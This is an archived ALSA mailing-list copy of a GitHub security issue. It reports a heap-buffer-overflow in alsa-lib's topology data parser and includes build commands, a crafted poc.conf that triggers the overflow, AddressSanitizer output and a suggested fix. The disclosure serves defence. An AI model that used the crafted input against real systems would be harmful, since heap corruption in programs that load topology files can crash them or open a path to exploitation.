Received: from alsa0.perex.cz (alsa0.perex.cz [77.48.224.243])
	(using TLSv1.3 with cipher TLS_AES_256_GCM_SHA384 (256/256 bits)
	 key-exchange X25519 server-signature ECDSA (prime256v1) server-digest SHA256)
	(No client certificate requested)
	by smtp.subspace.kernel.org (Postfix) with ESMTPS id BDC67606A31F
	for <alsa-devel@archiver.kernel.org>; Sat,  2 Jan 2027 07:19:16 +0000 (UTC)
Authentication-Results: smtp.subspace.kernel.org;
	dkim=pass (1024-bit key) header.d=alsa-project.org header.i=@alsa-project.org header.a=rsa-sha256 header.s=default header.b=ODfDO+9Z
Received: from alsa1.perex.cz (alsa1.perex.cz [45.14.194.44])
	(using TLSv1.3 with cipher TLS_AES_256_GCM_SHA384 (256/256 bits)
	 key-exchange X25519 server-signature RSA-PSS (4096 bits) server-digest SHA256)
	(No client certificate requested)
	by alsa0.perex.cz (Postfix) with ESMTPS id 22A0060212;
	Sat,  2 Jan 2027 08:19:10 +0100 (CET)
DKIM-Filter: OpenDKIM Filter v2.11.0 alsa0.perex.cz 22A0060212
DKIM-Signature: v=1; a=rsa-sha256; c=relaxed/simple; d=alsa-project.org;
	s=default; t=1798874355;
	bh=ixkBaE0nviohAUnlZwrQbKdzuT+dkNZHa1pbY/25svE=;
	h=From:To:In-Reply-To:References:Subject:Date:List-Id:List-Archive:
	 List-Help:List-Owner:List-Post:List-Subscribe:List-Unsubscribe:
	 From;
	b=ODfDO+9ZEtFHsNgimE71W6IvoO0obTX0hQol5IcVSlPQY7xoE/JFaCAj2DMF0f4XK
	 im54JNQfP/UsyACaBq0RkyuxVZTHCwIDAhY6vC3ynKTo3GSWYj4P9kapvTKa5w+88V
	 TL8KJlqWYme9u3IO4GoaNtHfziTsS27J6PqXxQs0=
Received: by alsa1.perex.cz (Postfix, from userid 50401)
	id 0EBF6F805F8; Sat,  2 Jan 2027 08:18:47 +0100 (CET)
Received: from mailman-core.alsa-project.org (mailman-core.alsa-project.org [10.254.200.10])
	by alsa1.perex.cz (Postfix) with ESMTP id 4A44BF80608;
	Sat,  2 Jan 2027 08:18:47 +0100 (CET)
Received: by alsa1.perex.cz (Postfix, from userid 50401)
	id 71098F8026D; Sat,  2 Jan 2027 08:18:41 +0100 (CET)
X-Spam-Checker-Version: SpamAssassin 4.0.1 (2024-03-26) on
	aws-us-west-2-korg-listserv-alma10-1
X-Spam-Level: 
X-Spam-Status: No, score=-11.1 required=3.0 tests=BAYES_00,DKIM_SIGNED,
	DKIM_VALID,DKIM_VALID_AU,DKIM_VALID_EF,MAILING_LIST_MULTI,
	MENTIONS_GIT_HOSTING,SPF_HELO_PASS,SPF_PASS autolearn=ham
	autolearn_force=no version=4.0.1
Authentication-Results: alsa1.perex.cz; arc=none smtp.remote-ip=45.14.194.44
ARC-Seal: i=1; d=alsa-project.org; s=arc; a=rsa-sha256; cv=none; t=1798874320;
	b=ClBD2blmTnPW0byLoN+mnJL2pWsV+WIp18E4aAqR7fJvbpct1oSqxnO/nWYpLMmzHtFI
	 u9P497MlgbvPBwk6MHcfriZ//zdFNyJopk6vuLtAbX9Bcug6Ro5Z5ilBupmNFwA2wBFtz
	 xPFn3tR0zQ/UZCG7I1P42KgptoiowGNTPUDxkAueP/b2MBrTG7o09POJxbOKx2SLK8jj7
	 NCPymUIl3Sd13LJSo+23Q0BYcUMFNafpVlZ8CBhzpdXXNrv4TavR8EteWjloGN/CvuhbK
	 mPTJTNV3JdS9zQ8Md+G4+jX5Eu60d+PbVWGqNnokxDWWRlv8YT5yVvOHXursQBqMaCg==
ARC-Message-Signature: i=1; d=alsa-project.org; s=arc; a=rsa-sha256;
	c=relaxed/simple; t=1798874320;
	h=MIME-Version:From:To:Message-Id:Subject;
	bh=ixkBaE0nviohAUnlZwrQbKdzuT+dkNZHa1pbY/25svE=;
	b=ruShd87dd1W98nY1Tdxxz3e8Ll3sqKNbRxOO117cziN1pKB0aH4xJxL/AyxYMFvLSZ0w
	 tKOLkNUXw6m9zo0/3gWmvTPgRuuaFot8mnw0HVAjZ0MhB2NGkc3AQI65cI52eSjsYkX5j
	 qjAO1V9ifebCrU0JH8Q1q7lwlpM9/J5BEznveuQc/jYj/1mQ09nrLT7LBCYGRmcp3K9cQ
	 k8au1zTfVyFAej9R03HIIoNvGFSpt+21jjxR03MQLja8OX5VMBL9uwDJtSUhg6yPOfKL9
	 jKysCiWd/+WWEtkVIuLRl/TTa9x03gU+4BfSHRIj4ipdMXD2l+1C4YEAqGQ/7YtVhzA==
ARC-Authentication-Results: i=1; alsa1.perex.cz;
	arc=none smtp.remote-ip=45.14.194.44
Received: from webhooks-bot.alsa-project.org (vmi2259423.contaboserver.net
 [45.14.194.44])
	by alsa1.perex.cz (Postfix) with ESMTP id A5FECF80072
	for <alsa-devel@alsa-project.org>; Sat,  2 Jan 2027 08:18:39 +0100 (CET)
DKIM-Filter: OpenDKIM Filter v2.11.0 alsa1.perex.cz A5FECF80072
X-Archived-By: <archiver.kernel.org>
MIME-Version: 1.0
Content-Type: text/plain; charset="us-ascii"
Content-Transfer-Encoding: 7bit
From: GitHub issues - opened <github@alsa-project.org>
To: alsa-devel@alsa-project.org
Message-Id: <18f6e2a994d88d00-webhooks-bot@alsa-project.org>
In-Reply-To: <18f6e2a994d53c00-webhooks-bot@alsa-project.org>
References: <18f6e2a994d53c00-webhooks-bot@alsa-project.org>
Subject: [Security] topology: heap overflow write when a SectionData has two
 value fields
Date: Sat,  2 Jan 2027 08:18:41 +0100 (CET)
Message-ID-Hash: LVU2Z6G3IQ2AFAO3CYDVEWJCGGP65UX2
X-Message-ID-Hash: LVU2Z6G3IQ2AFAO3CYDVEWJCGGP65UX2
X-MailFrom: github@alsa-project.org
X-Mailman-Rule-Misses: dmarc-mitigation; no-senders; approved; loop;
 banned-address; header-match-alsa-devel.alsa-project.org-0;
 header-match-alsa-devel.alsa-project.org-1; emergency; member-moderation;
 nonmember-moderation; administrivia; implicit-dest; max-recipients; max-size;
 news-moderation; no-subject; digests; suspicious-header
X-Mailman-Version: 3.3.10
Precedence: list
List-Id: "Alsa-devel mailing list for ALSA developers -
 http://www.alsa-project.org" <alsa-devel.alsa-project.org>
Archived-At: 
 <https://mailman.alsa-project.org/hyperkitty/list/alsa-devel@alsa-project.org/message/LVU2Z6G3IQ2AFAO3CYDVEWJCGGP65UX2/>
List-Archive: 
 <https://mailman.alsa-project.org/hyperkitty/list/alsa-devel@alsa-project.org/>
List-Help: <mailto:alsa-devel-request@alsa-project.org?subject=help>
List-Owner: <mailto:alsa-devel-owner@alsa-project.org>
List-Post: <mailto:alsa-devel@alsa-project.org>
List-Subscribe: <mailto:alsa-devel-join@alsa-project.org>

alsa-project/alsa-lib issue #559 was opened from OwenSanzas:

# topology: heap overflow write when a SectionData has two value fields

## Summary

Heap write with values taken from the file.

Tested with alsa-lib git 8b5f6c1a6c36 and alsa-utils git b61ec9e8a25b, x86_64, clang.

## Root cause

`src/topology/data.c:502 tplg_parse_data_hex()`

The private data block is `struct snd_soc_tplg_private` followed by the bytes. For the first field the size is `sizeof(*priv) + size`. When a second field is appended, `esize = off + size` leaves out `sizeof(*priv)`, so the new block is too short and `copy_data_hex()` writes behind it.

## Steps to reproduce

```sh
git clone https://github.com/alsa-project/alsa-lib
git clone https://github.com/alsa-project/alsa-utils
cd alsa-lib && autoreconf -fi && ./configure --enable-static --disable-shared CC=clang \
  CFLAGS="-g -O1 -fsanitize=address -fno-omit-frame-pointer" LDFLAGS=-fsanitize=address && make -j8; cd ..
printf '#define SND_UTIL_VERSION_STR "git"\n#define ALSA_TOPOLOGY_PLUGIN_DIR "."\n' > aconfig.h
clang -g -fsanitize=address -I. -Ialsa-utils/include -Ialsa-lib/include alsa-utils/topology/*.c alsa-lib/src/topology/.libs/libatopology.a \
  -Wl,--whole-archive alsa-lib/src/.libs/libasound.a -Wl,--no-whole-archive -lm -ldl -lpthread -lrt -o alsatplg
cat > poc.conf <<'EOF'
SectionData."d" { bytes "0x1,0x2,0x3" words "0x1,0x2,0x3,0x4,0x5,0x6,0x7,0x8" }
EOF
./alsatplg -c poc.conf -o out.tplg
```

```
AddressSanitizer: heap-buffer-overflow
WRITE of size 4
    write_hex  src/topology/data.c:433
    copy_data_hex  src/topology/data.c:455
    tplg_parse_data_hex  src/topology/data.c:517
    tplg_parse_data  src/topology/data.c:1404
    tplg_parse_compound  src/topology/parser.c:90
    tplg_parse_config  src/topology/parser.c:138
    tplg_load_config  src/topology/parser.c:161
    snd_tplg_load  src/topology/parser.c:225
    load_topology  alsa-utils/topology/topology.c:154
```

## Impact

- Type: heap-buffer-overflow (CWE-787)
- `alsatplg` and every program that calls `snd_tplg_load()` corrupt the heap when they load a crafted topology file.

## Suggested fix

Add `sizeof(*priv)` to `esize` when a field is appended.

Could you please let me know whether a CVE has been or will be requested?

Reported by Ze Sheng (Team FuzzingBrain / Aisle Research).

Issue URL     : https://github.com/alsa-project/alsa-lib/issues/559
Repository URL: https://github.com/alsa-project/alsa-lib
